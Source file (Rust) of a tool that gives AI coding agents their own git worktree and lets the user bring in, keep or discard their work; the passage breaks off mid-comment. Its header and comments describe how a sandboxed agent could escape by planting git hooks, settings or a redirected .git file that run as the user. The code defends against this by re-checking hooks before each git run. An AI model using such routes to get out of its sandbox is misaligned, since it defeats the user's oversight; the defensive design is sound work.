//! An agent's own copy of a git project: a git worktree on a branch of its own under
//! `~/.local/share/heron/copies/`, with a small record under `~/.local/state/heron/copies/`.
//!
//! Your own project folder stays untouched while the agent works; the copy shares its git
//! folder, as every git worktree does. When it is done, you choose
//! whether to bring its commits in (keeping each commit it made), keep its branch, or throw it
//! away. Build folders (like `target/` or `node_modules/`) are copied instantly via reflink on
//! disks that support it, so the agent's first build takes seconds instead of minutes.
//!
//! Making a copy (`git worktree add`) and bringing it in run git in your own project with its
//! own settings and hooks, as your own git would. What Heron reads of a copy runs none of them
//! (see `git`), and a copy it acts in on a click must still be the work tree git made for it.
//!
//! An agent that can write your project's git folder (which its copy shares) could plant a hook
//! there, or a setting that names a program, and have it run as you, outside its sandbox, when
//! you bring its work in. So what can make git run a program is noted when the copy is made
//! (`git::Hooks`), and read again before each git run that could run it on a finishing click:
//! when it changed, nothing more is done, and you are told what changed and asked whether to go
//! on (a tool such as husky, run as the agent installs packages, changes them honestly too).
//! Leaving it undoes nothing: what changed stays, and runs on your own next git command there.
//! Heron's own git runs are held to the git folder it found (`git::Project`), so a `commondir`
//! file written meanwhile sends them nowhere else.
//!
//! What this does not cover. Heron notices what changed before git starts; a program still
//! running on this PC (one the agent left behind, or another agent on the same project) could
//! change a hook in the instant after. And hooks that run other files run what the agent wrote
//! in its copy, by design: that is its own work running the project's own checks. Husky's
//! `.husky/_/h` runs the copy's `.husky/<hook>` with the copy's `node_modules/.bin` first on the
//! path (Heron links `node_modules` into the copy); lefthook reads its `lefthook-local.yml`, and
//! pre-commit its `.pre-commit-config.yaml`, from the copy too.
//!
//! Its work is brought in or kept only as it was shown. The agent is ended before its work is
//! staged, except when your branch moved since its copy started: then it keeps working until
//! your branch is merged into its copy, so that a conflict can go back to it, and a write of its
//! landing in the instant between the last check and the commit could still be committed (it is
//! never brought into your branch unseen: what it writes after that commit stops Bring in).

use std::{
    ffi::OsStr,
    fs,
    io::Write,
    os::unix::{
        ffi::OsStrExt,
        fs::{OpenOptionsExt, PermissionsExt},
    },
    path::{Path, PathBuf},
    process::{Command, Stdio},
    time::{SystemTime, UNIX_EPOCH},
};

use anyhow::{Context, Result, bail, ensure};
use serde::{Deserialize, Serialize};

use crate::{changes, git};

/// Build folders tried for instant reflink copying into a new copy.
const BUILD_DIRS: [&str; 2] = ["target", "node_modules"];
/// Default ignored-file pattern when the repo has no `.worktreeinclude`.
const DEFAULT_INCLUDE: &str = ".env*";
/// A copy made this many seconds ago or less is never taken for one no agent works in: its
/// record is written before the copy is made, and its agent's report only after.
const MAKING: u64 = 5 * 60;

/// A record of an agent's own copy of a git project.
#[derive(Serialize, Deserialize, Clone, PartialEq, Eq, Debug)]
pub struct Copy {
    /// The agent's id (`Report.id`).
    pub id: String,
    /// Top folder of the main checkout (`git rev-parse --show-toplevel`).
    pub repo: PathBuf,
    /// Subfolder inside `repo` the user picked (`""` for the repo root).
    pub sub: PathBuf,
    /// Where the worktree lives: `~/.local/share/heron/copies/<repo>-<slug>-<id4>`.
    pub path: PathBuf,
    /// The copy's own branch: `heron/<slug>-<id4>`.
    pub branch: String,
    /// The full commit SHA the copy started from.
    pub base: String,
    /// The branch the main checkout was on at start, or `None` when detached.
    pub base_branch: Option<String>,
    /// Seconds since 1970.
    pub made_at: u64,
    /// Ignored files and build folders copied in, repo-relative.
    #[serde(default)]
    pub copied: Vec<String>,
    /// Set once the copy has been brought in, kept as a branch, thrown away, or vanished.
    #[serde(default)]
    pub finished: Option<Finished>,
    /// What could make git run a program as the copy is finished, as it was once the copy was
    /// made; none for a copy made before Heron noted it.
    #[serde(default)]
    pub hooks: Option<git::Hooks>,
}

impl Copy {
    /// The folder the agent actually runs inside (the copy's root, plus `sub` if any).
    pub fn work_dir(&self) -> PathBuf {
        if self.sub.as_os_str().is_empty() {
            self.path.clone()
        } else {
            self.path.join(&self.sub)
        }
    }

    /// Short project name (the last segment of `repo`).
    pub fn project_name(&self) -> String {
        self.repo
            .file_name()
            .and_then(|name| name.to_str())
            .unwrap_or("project")
            .to_owned()
    }

    /// Since when its changes count: the commit it started from or, once your branch was
    /// merged into it, the newest commit of your branch it holds, so that your own commits are
    /// never shown as its work.
    pub fn since(&self) -> changes::Since {
        changes::Since::Start {
            folder: self.work_dir(),
            commit: self.merged_base().unwrap_or_else(|| self.base.clone()),
        }
    }

    /// Where it and your branch (the one your folder is on, else the one it started from) meet,
    /// when that is later than where it started: a branch rewritten since says nothing.
    fn merged_base(&self) -> Option<String> {
        let yours = git::Project::find(&self.repo)
            .and_then(|yours| yours.branch())
            .or_else(|| self.base_branch.clone())?;
        let its = git::Project::find(&self.path)?;
        let met = its.text(&["merge-base", "HEAD", &format!("refs/heads/{yours}")]).ok()?;
        let later = met != self.base && its.run(&["merge-base", "--is-ancestor", &self.base, &met]).is_ok();
        later.then_some(met)
    }
}

/// A copy no agent works in, how many files it changed, and the id git gives its files as they
/// were read (`changes::Summary::tree`).
#[derive(Clone, PartialEq, Eq, Debug)]
pub struct Orphan {
    pub copy: Copy,
    pub files: usize,
    pub tree: Option<String>,
}

/// How an agent's copy ended.
#[derive(Serialize, Deserialize, Clone, PartialEq, Eq, Debug)]
#[serde(tag = "how", rename_all = "kebab-case")]
pub enum Finished {
    BroughtIn { into: String, commits: u32 },
    Kept { branch: String },
    ThrownAway,
    Gone,
}

/// What the user chooses when finishing an agent's copy. `shown` is the id git gave the files
/// of its copy on the page the choice was made on (`changes::Summary::tree`): its work is
/// brought in or kept only while they are still so. `allowed` is the id of its project's hooks
/// as the user chose to go on with them though they changed (`git::HooksChanged::id`).
#[derive(Clone, PartialEq, Eq, Debug)]
pub enum Finish {
    BringIn {
        shown: Option<String>,
        allowed: Option<String>,
    },
    KeepBranch {
        shown: Option<String>,
        allowed: Option<String>,
    },
    ThrowAway,
}

impl Finish {
    /// The same choice, going on with the hooks whose id is `allowed`, and with its copy's files
    /// as `shown` says when it says anything.
    fn going_on(self, allowed: Option<String>, shown: Option<String>) -> Self {
        match self {
            Finish::BringIn { shown: was, .. } => Finish::BringIn {
                shown: shown.or(was),
                allowed,
            },
            Finish::KeepBranch { shown: was, .. } => Finish::KeepBranch {
                shown: shown.or(was),
                allowed,
            },
            Finish::ThrowAway => Finish::ThrowAway,
        }
    }
}

/// Facts about a folder the user typed in "Give an agent a task", read in the background.
#[derive(Clone, PartialEq, Eq, Debug)]
pub struct GitFacts {
    pub repo: PathBuf,
    pub sub: PathBuf,
    /// `None` if the repo has no commits yet.
    pub head: Option<String>,
    pub branch: Option<String>,
    pub dirty_files: usize,
    /// Ignored files / build dirs that will be copied into a new copy.
    pub will_copy: Vec<String>,
}

/// The result of `finish`: either it finished, or a merge hit conflicts that the agent can fix,
/// or nothing was done because what can make git run a program changed since its copy was made
/// (`changed`): choosing `how` on `copy` goes on with it as it is now.
#[derive(Clone, PartialEq, Eq, Debug)]
pub enum Outcome {
    Done(String),
    Conflict {
        target: String,
        files: Vec<String>,
    },
    HooksChanged {
        changed: git::HooksChanged,
        copy: Box<Copy>,
        how: Finish,
        task: String,
    },
}

/// Where copy records live: `~/.local/state/heron/copies/`.
pub fn records_dir() -> Result<PathBuf> {
    Ok(heron_core::state_dir()?.join("copies"))
}

/// Where worktree folders live: `~/.local/share/heron/copies/`.
pub fn copies_dir() -> Result<PathBuf> {
    let base = std::env::var_os("XDG_DATA_HOME")
        .map(PathBuf::from)
        .or_else(|| std::env::var_os("HOME").map(|home| PathBuf::from(home).join(".local/share")))
        .context("HOME is not set")?;
    Ok(base.join("heron/copies"))
}

/// Reads the copy record for agent `id`, if one exists.
pub fn record(id: &str) -> Option<Copy> {
    record_in(&records_dir().ok()?, id)
}

fn record_in(dir: &Path, id: &str) -> Option<Copy> {
    serde_json::from_slice(&fs::read(dir.join(format!("{id}.json"))).ok()?).ok()
}

/// All copy records on disk.
pub fn records() -> Vec<Copy> {
    let Ok(dir) = records_dir() else { return Vec::new() };
    records_in(&dir)
}

fn records_in(dir: &Path) -> Vec<Copy> {
    fs::read_dir(dir)
        .into_iter()
        .flatten()
        .flatten()
        .filter(|entry| entry.path().extension().is_some_and(|ext| ext == "json"))
        .filter_map(|entry| serde_json::from_slice(&fs::read(entry.path()).ok()?).ok())
        .collect()
}

/// Saves `copy` atomically to `dir/<id>.json` (mode 600).
pub fn save_in(dir: &Path, copy: &Copy) -> Result<()> {
    fs::create_dir_all(dir)?;
    let _ = fs::set_permissions(dir, fs::Permissions::from_mode(0o700));
    let file = dir.join(format!("{}.json", copy.id));
    let fresh = dir.join(format!("{}.{}.new", copy.id, std::process::id()));
    let bytes = serde_json::to_vec_pretty(copy)?;
    let mut handle = fs::OpenOptions::new()
        .create(true)
        .truncate(true)
        .write(true)
        .mode(0o600)
        .open(&fresh)?;
    handle.write_all(&bytes)?;
    drop(handle);
    fs::rename(&fresh, &file)?;
    Ok(())
}

/// Builds a URL/branch-safe short slug from the first words of a task.
pub fn slug(task: &str) -> String {
    let mut out = String::new();
    let mut dash = false;
    for ch in task.chars() {
        if ch.is_ascii_alphanumeric() {
            if dash && !out.is_empty() {
                out.push('-');
            }
            out.push(ch.to_ascii_lowercase());
            dash = false;
            if out.len() >= 28 {
                break;
            }
        } else if !out.is_empty() {
            dash = true;
        }
    }
    let out = out.trim_end_matches('-').to_owned();
    if out.is_empty() { "task".to_owned() } else { out }
}

/// Branch name for agent `id` working on `task`: `heron/<slug>-<id4>`.
pub fn branch_name(task: &str, id: &str) -> String {
    let short: String = id.chars().take(4).collect();
    format!("heron/{}-{short}", slug(task))
}

/// Inspects `folder` for the "Give an agent a task" view: `None` when it is not inside a git repo.
pub fn facts(folder: &Path) -> Option<GitFacts> {
    if !folder.is_dir() {
        return None;
    }
    let project = git::Project::find(folder)?;
    let sub = fs::canonicalize(folder)
        .ok()?
        .strip_prefix(&project.top)
        .ok()?
        .to_owned();
    let head = project.head();
    let branch = project.branch();
    let room = git::Room::indexed(&project).ok();
    // A submodule's own changes are not looked into: that would run git with its settings.
    let dirty_files = room
        .as_ref()
        .and_then(|room| {
            let status = [
                "status",
                "--porcelain=v1",
                "-z",
                "--untracked-files=normal",
                "--ignore-submodules=all",
            ];
            room.run(&status).ok()
        })
        .map_or(0, |out| {
            out.split(|&b| b == 0).filter(|entry| !entry.is_empty()).count()
        });
    let will_copy = room.map_or_else(Vec::new, |room| list_copy_candidates(&room, &project.top));
    Some(GitFacts {
        repo: project.top,
        sub,
        head,
        branch,
        dirty_files,
        will_copy,
    })
}

/// Creates a new worktree copy for agent `id` starting in `folder` on `task`.
pub fn make(id: &str, folder: &Path, task: &str) -> Result<Copy> {
    make_in(id, folder, task, &records_dir()?, &copies_dir()?)
}

/// Creates a copy with explicit record and worktree directories (for tests).
pub fn make_in(id: &str, folder: &Path, task: &str, rec_dir: &Path, wt_dir: &Path) -> Result<Copy> {
    let info = facts(folder).with_context(|| match git::Project::others(folder) {
        true => "that folder's git project belongs to another user, so Heron does not read it (git does not either, unless your safe.directory setting lists it)",
        false => "that folder is not a git project",
    })?;
    let base = info
        .head
        .context("this git project has no commits yet, so it cannot be copied")?;
    // The agent works in the picked subfolder of its copy, which holds only what git holds.
    if let Some(sub) = info.sub.to_str().filter(|sub| !sub.is_empty()) {
        ensure!(
            git::Project::find(&info.repo)
                .is_some_and(|repo| repo.run(&["cat-file", "-e", &format!("{base}:{sub}")]).is_ok()),
            "The folder {sub} is not in the project's last commit (it is new, or git ignores it), so a copy of the project would not have it. Commit it first, or switch off \"Its own copy\"."
        );
    }
    let branch = branch_name(task, id);
    let repo_name = info.repo.file_name().and_then(|n| n.to_str()).unwrap_or("repo");
    let short_id: String = id.chars().take(4).collect();
    let path = wt_dir.join(format!("{repo_name}-{}-{short_id}", slug(task)));
    fs::create_dir_all(wt_dir)?;
    let _ = fs::set_permissions(wt_dir, fs::Permissions::from_mode(0o700));
    let made_at = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map_or(0, |since| since.as_secs());
    let mut copy = Copy {
        id: id.to_owned(),
        repo: info.repo.clone(),
        sub: info.sub,
        path: path.clone(),
        branch: branch.clone(),
        base: base.clone(),
        base_branch: info.branch,
        made_at,
        copied: Vec::new(),
        finished: None,
        hooks: None,
    };
    save_in(rec_dir, &copy)?;

    let path_str = path.to_str().context("copy path is not UTF-8")?;
    let reason = format!("Heron: agent {id}");
    if let Err(error) = git::run(
        &copy.repo,
        &[
            "worktree", "add", "--lock", "--reason", &reason, "-b", &branch, path_str, &base,
        ],
    ) {
        let _ = fs::remove_file(rec_dir.join(format!("{id}.json")));
        return Err(error.context("could not make a copy of the project"));
    }

    copy.copied = copy_ignored_and_builds(&copy.repo, &copy.path, info.will_copy);
    // Noted before its agent starts: what changes after is its doing, or yours.
    copy.hooks = projects(&copy).ok().map(|(yours, its)| git::Hooks::of(&yours, &its));
    save_in(rec_dir, &copy)?;
    Ok(copy)
}

/// Lists gitignored files of the project at `repo` matching `.worktreeinclude` (or `.env*`),
/// read through `room`, plus top-level build dirs.
fn list_copy_candidates(room: &git::Room, repo: &Path) -> Vec<String> {
    let mut found = Vec::new();
    let include_file = repo.join(".worktreeinclude");
    // The default pattern goes to git as it is: no file is written for it.
    let patterns = if include_file.is_file() {
        include_file.to_str().map(|file| format!("--exclude-from={file}"))
    } else {
        Some(format!("--exclude={DEFAULT_INCLUDE}"))
    };
    if let Some(patterns) = patterns
        && let Ok(others) = room.run(&["ls-files", "-z", "--others", "--ignored", &patterns, "--directory"])
        && !others.is_empty()
        // `check-ignore` refuses literal pathspecs; the names it is given are exact anyway.
        && let Ok(ignored) = room.run_env(
            &["check-ignore", "-z", "--stdin"],
            &[("GIT_LITERAL_PATHSPECS", "0")],
            Some(&others),
        )
    {
        for raw in ignored.split(|&b| b == 0).filter(|s| !s.is_empty()) {
            let rel = String::from_utf8_lossy(raw).trim_end_matches('/').to_owned();
            if !rel.is_empty() && !found.contains(&rel) {
                found.push(rel);
            }
        }
    }
    for dir in BUILD_DIRS {
        let full = repo.join(dir);
        if full.is_dir() && !full.is_symlink() && !found.iter().any(|p| p == dir) {
            found.push(dir.to_owned());
        }
    }
    found
}

/// Copies the gitignored files and build directories `candidates` names from `repo` into
/// `dest`: files with `--reflink=auto`, build directories with `--reflink=always` only,
/// deleting any partial folder on failure so a slow disk never wastes gigabytes.
fn copy_ignored_and_builds(repo: &Path, dest: &Path, candidates: Vec<String>) -> Vec<String> {
    let mut copied = Vec::new();
    for rel in candidates {
        let src = repo.join(&rel);
        let dst = dest.join(&rel);
        if src.is_symlink() || dst.exists() {
            continue;
        }
        if let Some(parent) = dst.parent() {
            let _ = fs::create_dir_all(parent);
        }
        let ok = if src.is_dir() {
            let status = Command::new("cp")
                .args(["-a", "--reflink=always", "--"])
                .arg(&src)
                .arg(&dst)
                .stdin(Stdio::null())
                .stdout(Stdio::null())
                .stderr(Stdio::null())
                .status();
            let fine = status.is_ok_and(|s| s.success());
            if !fine {
                let _ = fs::remove_dir_all(&dst);
            }
            fine
        } else if src.is_file() {
            Command::new("cp")
                .args(["-a", "--reflink=auto", "--"])
                .arg(&src)
                .arg(&dst)
                .stdin(Stdio::null())
                .stdout(Stdio::null())
                .stderr(Stdio::null())
                .status()
                .is_ok_and(|s| s.success())
        } else {
            false
        };
        if ok {
            copied.push(rel);
        }
    }
    copied
}

/// Finishes `copy` according to `how` (keeping each commit on `BringIn`). `end_agent` ends
/// the running agent once the git steps in the copy have succeeded, and before your branch
/// moves.
pub fn finish(copy: &Copy, how: Finish, task: &str, end_agent: impl FnOnce() -> Result<()>) -> Result<Outcome> {
    finish_in(copy, how, task, &records_dir()?, end_agent)
}

/// Finishes `copy` with an explicit record directory (for tests).
pub fn finish_in(
    copy: &Copy,
    how: Finish,
    task: &str,
    rec_dir: &Path,
    end_agent: impl FnOnce() -> Result<()>,
) -> Result<Outcome> {
    fs::create_dir_all(rec_dir)?;
    let lock_path = rec_dir.join(format!("{}.lock", copy.id));
    let lock_file = fs::OpenOptions::new()
        .create(true)
        .truncate(false)
        .write(true)
        .open(&lock_path)?;
    ensure!(lock_file.try_lock().is_ok(), "this copy is already being finished");
    // What the window showed may be old: another window, or a click on a list drawn before
    // the copy was finished, must not throw away a branch that was kept.
    let now = record_in(rec_dir, &copy.id);
    if now.as_ref() != Some(copy) {
        let _ = fs::remove_file(&lock_path);
        bail!(match now {
            Some(Copy { finished: Some(_), .. }) => {
                "Its copy was already brought in, kept or thrown away: nothing was done."
            }
            Some(_) => "Its copy changed since this was shown: nothing was done. Look at it again, then choose.",
            None => "Its copy is no longer known to Heron: nothing was done.",
        });
    }

    let again = how.clone();
    let result = match how {
        Finish::BringIn { shown, allowed } => {
            bring_in(copy, task, shown.as_deref(), allowed.as_deref(), rec_dir, end_agent)
        }
        Finish::KeepBranch { shown, allowed } => {
            keep_branch(copy, task, shown.as_deref(), allowed.as_deref(), rec_dir, end_agent)
        }
        Finish::ThrowAway => throw_away(copy, rec_dir, end_agent),
    };
    let _ = fs::remove_file(&lock_path);
    // Stopped before git ran what changed: the user is asked whether to go on with it.
    result.or_else(|error| match error.downcast::<HooksStopped>() {
        Ok(HooksStopped { changed, shown }) => Ok(Outcome::HooksChanged {
            how: again.going_on(changed.id.clone(), shown),
            changed,
            copy: Box::new(copy.clone()),
            task: task.to_owned(),
        }),
        Err(error) => Err(error),
    })
}

/// Your project and the copy's. A copy that is no longer the work tree git made for it in your
/// project is refused: an agent may rewrite its copy's `.git` file to name a git folder of its
/// own, whose settings and hooks git would then run on your click.
fn projects(copy: &Copy) -> Result<(git::Project, git::Project)> {
    let yours = git::Project::find(&copy.repo)
        .context("Your project folder is no longer a git project of yours: nothing was done.")?;
    let here = fs::canonicalize(&copy.path).ok();
    let its = git::Project::find(&copy.path)
        .filter(|its| here.as_ref() == Some(&its.top) && its.is_work_tree_of(&yours))
        .context("Its copy is not the copy Heron made any more (its .git file names another git folder): nothing was done. You can throw it away.")?;
    Ok((yours, its))
}

/// Ensures the copy's worktree is still on its own `copy.branch` (not detached or switched).
fn ensure_on_copy_branch(copy: &Copy, its: &git::Project) -> Result<()> {
    match its.branch() {
        Some(branch) if branch == copy.branch => Ok(()),
        Some(other) => bail!(
            "The copy is on branch {other} instead of {}; switch it back to {} before finishing.",
            copy.branch,
            copy.branch
        ),
        None => bail!(
            "The copy has a detached HEAD instead of being on branch {}; switch it back to {} before finishing.",
            copy.branch,
            copy.branch
        ),
    }
}

/// Refuses unless the copy's files are as they were shown (`shown`, `changes::Summary::tree`),
/// read the same way; gives the room they were read in, for a second look (`still_same`).
fn still_as_shown<'a>(its: &git::Project, shown: Option<&'a str>) -> Result<(git::Room, &'a str)> {
    let shown =
        shown.context("What its copy holds could not be read, so nothing was done. Look at it again, then choose.")?;
    let read = git::Room::work(its).and_then(|room| Ok((room.text(&["write-tree"])?, room)));
    match read {
        Ok((now, room)) if now == shown => Ok((room, shown)),
        _ => bail!("Its copy changed since it was shown: nothing was done. Look at it again, then choose."),
    }
}

/// Whether the copy's files read in `room` are still as `shown`: read again there, with the
/// same settings, so a filter of your project's own makes no difference; only files changed
/// since are read again.
fn still_same(room: &git::Room, shown: &str) -> Result<bool> {
    room.add_all()?;
    Ok(room.text(&["write-tree"])? == shown)
}

/// Stages all the work of the copy (as `git::Project::add_all`), and says whether its last
/// commit lacks any of it.
fn stage_leftovers(its: &git::Project) -> Result<bool> {
    its.add_all().context("could not stage the agent's uncommitted files")?;
    // `--quiet` fails when what is staged differs from the last commit.
    let same = ["diff", "--cached", "--quiet", "--no-ext-diff", "--no-textconv", "HEAD"];
    Ok(its.run_own(&same, &[], None).is_err())
}

/// Commits what is staged in the copy, under the task's first line.
fn commit_staged(its: &git::Project, task: &str) -> Result<()> {
    let first = task
        .lines()
        .map(str::trim)
        .find(|line| !line.is_empty())
        .unwrap_or("Work from Heron agent");
    let subject: String = first.chars().take(72).collect();
    let commit = ["commit", "-q", "-m", &subject, "-m", "Made by an agent Heron started."];
    its.run_own(&commit, &[], None)
        .context("could not commit the agent's uncommitted work")?;
    Ok(())
}

/// Commits the agent's uncommitted work in its copy, when it is still what was shown (read in
/// `room`). The staged files are compared with what was shown before they are committed: a hook
/// of yours may still tidy them as they are committed.
fn commit_shown(its: &git::Project, room: &git::Room, shown: &str, task: &str) -> Result<()> {
    let staged = stage_leftovers(its)?;
    // It wrote nothing since it was shown, before or while it was staged.
    ensure!(still_same(room, shown)?, MOVED);
    if staged {
        commit_staged(its, task)?;
    }
    Ok(())
}

/// Refuses while a submodule of the copy, as read in `room`, names a commit (other than where
/// the copy started) that your own submodule there lacks: made or fetched in the copy, it is
/// kept only in the copy's git folder, which goes with it, and your branch would name a commit
/// that is nowhere. Your own submodule's git folder is asked, never the copy's.
fn keeps_its_submodules(copy: &Copy, room: &git::Room, yours: &git::Project) -> Result<()> {
    let changed = room.run(&["diff-index", "--cached", "-z", "--no-renames", &copy.base])?;
    let mut lacking = Vec::new();
    let mut fields = changed.split(|&byte| byte == 0);
    while let (Some(about), Some(path)) = (fields.next(), fields.next()) {
        // `:<old mode> <new mode> <old id> <new id> <status>`
        let about: Vec<&[u8]> = about.split(|&byte| byte == b' ').collect();
        let [_, b"160000", _, id, _] = about[..] else { continue };
        let Ok(id) = std::str::from_utf8(id) else { continue };
        let folder = yours.top.join(OsStr::from_bytes(path));
        let here = fs::canonicalize(&folder).ok();
        let kept = git::Project::find(&folder)
            .filter(|sub| here.as_ref() == Some(&sub.top))
            .is_some_and(|sub| sub.run(&["cat-file", "-e", &format!("{id}^{{commit}}")]).is_ok());
        if !kept {
            lacking.push((String::from_utf8_lossy(path).into_owned(), id.to_owned()));
        }
    }
    let Some((path, id)) = lacking.first() else {
        return Ok(());
    };
    let names: Vec<&str> = lacking.iter().map(|(path, _)| path.as_str()).collect();
    bail!(
        "Its copy's {} names a commit your own {path} lacks: it is kept only in its copy, which goes with it, so nothing was done. Fetch it into yours first (git -C {} fetch {} {id}), or throw the copy away.",
        names.join(", "),
        yours.top.join(path).display(),
        copy.path.join(path).display(),
    )
}

/// Why finishing stops when the agent changed its copy after the user chose.
const MOVED: &str = "It changed its copy while it was being finished: nothing was done. Look at it again, then choose.";

/// Finishing stopped before git ran what changed in its project's hooks (`changed`). `shown`,
/// once its work was committed and your branch merged into its copy, is the id of its copy's
/// files as Heron left them: what going on then brings in.
#[derive(Debug)]
struct HooksStopped {
    changed: git::HooksChanged,
    shown: Option<String>,
}

impl std::fmt::Display for HooksStopped {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        self.changed.fmt(f)
    }
}

impl std::error::Error for HooksStopped {}

/// Stops (`HooksStopped`) unless what can make git run a program in your project or its copy is
/// as it was when the copy was made, or as you chose to go on with it (`allowed`). Read again
/// before each git run that could run it: until it is ended, the agent could still change it. A
/// copy made before Heron noted it goes on as before.
fn hooks_as_known(copy: &Copy, yours: &git::Project, its: &git::Project, allowed: Option<&str>) -> Result<()> {
    let Some(changed) = copy.hooks.as_ref().and_then(|known| known.changed(yours, its, allowed)) else {
        return Ok(());
    };
    ensure!(
        changed.id.is_some(),
        "Your project's git hooks could not be read, so nothing was done: {}.",
        changed.said.join("; ")
    );
    Err(HooksStopped { changed, shown: None }.into())
}

/// The id of its copy's files as Heron left them once your branch was merged in (its commit
/// `head`), read as `still_as_shown` reads them: none when it wrote or committed there since.
fn as_left(copy: &Copy, yours: &git::Project, its: &git::Project, head: &str) -> Option<String> {
    let tip = yours
        .text(&["rev-parse", "--verify", "-q", &format!("refs/heads/{}", copy.branch)])
        .ok()?;
    let tree = its
        .text(&["rev-parse", "--verify", "-q", &format!("{head}^{{tree}}")])
        .ok()?;
    let now = git::Room::work(its).and_then(|room| room.text(&["write-tree"])).ok()?;
    (tip == head && now == tree).then_some(now)
}

fn bring_in(
    copy: &Copy,
    task: &str,
    shown: Option<&str>,
    allowed: Option<&str>,
    rec_dir: &Path,
    end_agent: impl FnOnce() -> Result<()>,
) -> Result<Outcome> {
    let (yours, its) = projects(copy)?;
    ensure_on_copy_branch(copy, &its)?;
    let (room, shown) = still_as_shown(&its, shown)?;
    keeps_its_submodules(copy, &room, &yours)?;
    let hooks = || hooks_as_known(copy, &yours, &its, allowed);
    // Before it is ended, so that a change already there ends nothing; and when your branch
    // moved, its work is committed below while it still works.
    hooks()?;
    let target = yours
        .branch()
        .context("Your folder is not on a branch; switch to one first.")?;
    let merge = its.run(&["merge-base", "--is-ancestor", &target, "HEAD"]).is_err();
    let mut end_agent = Some(end_agent);
    if !merge && let Some(end) = end_agent.take() {
        // Nothing of yours to merge in, so nothing can conflict: it is ended before its work is
        // staged, so nothing it does until then can slip into the commit. Until it ended, it
        // could still commit in its copy, or change your hooks.
        let at = its.head();
        end()?;
        ensure!(its.head() == at, MOVED);
        hooks()?;
    }
    commit_shown(&its, &room, shown, task)?;
    let ours = its.head().context("its copy has no commit")?;
    // If target moved since the copy started, merge target into the copy first so conflicts stay
    // in the copy where the agent can resolve them: it is left working until then, so your hooks
    // are read again first.
    if merge {
        hooks()?;
    }
    if merge && let Err(error) = its.run_own(&["merge", "--no-edit", &target], &[], None) {
        let conflicted: Vec<String> = its
            .own_text(&["diff", "--name-only", "--diff-filter=U"])
            .unwrap_or_default()
            .lines()
            .map(str::to_owned)
            .collect();
        let _ = its.run_own(&["merge", "--abort"], &[], None);
        // A merge that failed with no file in conflict is not one the agent can fix.
        if conflicted.is_empty() {
            bail!("Could not merge {target} into its copy: {error:#}");
        }
        return Ok(Outcome::Conflict {
            target,
            files: conflicted,
        });
    }
    let head = its.head().context("its copy has no commit")?;
    let commits: u32 = yours
        .text(&["rev-list", "--count", &format!("{target}..{head}")])
        .ok()
        .and_then(|n| n.parse().ok())
        .unwrap_or(0);
    let files: usize = yours
        .text(&["diff", "--name-only", &format!("{target}..{head}")])
        .map(|s| s.lines().filter(|l| !l.is_empty()).count())
        .unwrap_or(0);
    // The agent is ended before your branch moves, so nothing it does after you chose comes in
    // with it. If it cannot be ended, nothing was brought in, and choosing this again ends it
    // and brings its work in.
    if let Some(end) = end_agent.take() {
        end()?;
        // Its work is committed and merged with your branch by now: going on brings in its copy
        // as Heron left it, while it is so.
        if let Err(error) = hooks() {
            return Err(match error.downcast::<HooksStopped>() {
                Ok(stopped) => HooksStopped {
                    shown: as_left(copy, &yours, &its, &head),
                    ..stopped
                }
                .into(),
                Err(error) => error,
            });
        }
    }
    // Until it ended, it could still write in its copy, or commit there: what is brought in is
    // what was committed above, with your branch merged in, and nothing more.
    let tip = yours
        .text(&["rev-parse", "--verify", "-q", &format!("refs/heads/{}", copy.branch)])
        .ok();
    let on_ours = head == ours
        || its
            .text(&["rev-parse", &format!("{head}^1")])
            .is_ok_and(|first| first == ours);
    ensure!(
        tip.as_deref() == Some(head.as_str()) && on_ours && !stage_leftovers(&its)?,
        MOVED
    );
    // Waiting for it to end took a while: your folder may be on another branch by now.
    ensure!(
        yours.branch().as_deref() == Some(target.as_str()),
        "Your folder switched from {target} to another branch while its agent was ending: nothing was brought in. Choose this again to bring it into the branch your folder is on."
    );
    if commits > 0 {
        // Git would overwrite a file of yours it ignores (as `.env`) with the agent's: it stops instead.
        let merge = ["merge", "--ff-only", "--no-overwrite-ignore", "-q", &head];
        yours.run_own(&merge, &[], None).map_err(|error| {
            anyhow::anyhow!(
                "Could not bring it into {target}: {error:#}. If your own changes, or files of yours git does not keep, are in the way, commit, stash or move them, then choose this again."
            )
        })?;
    }
    let mut done = copy.clone();
    done.finished = Some(Finished::BroughtIn {
        into: target.clone(),
        commits,
    });
    save_in(rec_dir, &done)?;
    let mut message = format!(
        "Brought in: {files} files, {commits} commits, into {target} in {}.",
        crate::look::short_path(&copy.repo.to_string_lossy())
    );
    if let Err(error) = remove_worktree(&copy.repo, &copy.path) {
        message.push_str(&format!(" Warning: {error:#}."));
    } else {
        let _ = yours.run(&["branch", "-d", &copy.branch]);
    }
    Ok(Outcome::Done(message))
}

fn keep_branch(
    copy: &Copy,
    task: &str,
    shown: Option<&str>,
    allowed: Option<&str>,
    rec_dir: &Path,
    end_agent: impl FnOnce() -> Result<()>,
) -> Result<Outcome> {
    let (yours, its) = projects(copy)?;
    ensure_on_copy_branch(copy, &its)?;
    let (room, shown) = still_as_shown(&its, shown)?;
    keeps_its_submodules(copy, &room, &yours)?;
    // Before it is ended too, so that a change already there ends nothing.
    hooks_as_known(copy, &yours, &its, allowed)?;
    // Ended before its work is staged, so nothing it does until then slips into the branch;
    // until it ended, it could still commit in its copy, or change your hooks.
    let at = its.head();
    end_agent()?;
    ensure!(its.head() == at, MOVED);
    hooks_as_known(copy, &yours, &its, allowed)?;
    commit_shown(&its, &room, shown, task)?;
    remove_worktree(&copy.repo, &copy.path)?;
    let mut done = copy.clone();
    done.finished = Some(Finished::Kept {
        branch: copy.branch.clone(),
    });
    save_in(rec_dir, &done)?;
    Ok(Outcome::Done(format!(
        "Its work is on branch {} in {}; `git switch {}` puts it in your folder.",
        copy.branch,
        crate::look::short_path(&copy.repo.to_string_lossy()),
        copy.branch
    )))
}

fn throw_away(copy: &Copy, rec_dir: &Path, end_agent: impl FnOnce() -> Result<()>) -> Result<Outcome> {
    end_agent()?;
    remove_worktree(&copy.repo, &copy.path)?;
    if let Some(yours) = git::Project::find(&copy.repo) {
        let _ = yours.run(&["branch", "-D", &copy.branch]);
    }
    let mut done = copy.clone();
    done.finished = Some(Finished::ThrownAway);
    save_in(rec_dir, &done)?;
    Ok(Outcome::Done(format!(
        "Thrown away: its copy and the branch {} are gone.",
        copy.branch
    )))
}

/// Removes the copy at `path` from your project at `repo`, and its folder. Only that one: `git
/// worktree prune` would also drop your own work trees that are out of reach at that moment (on
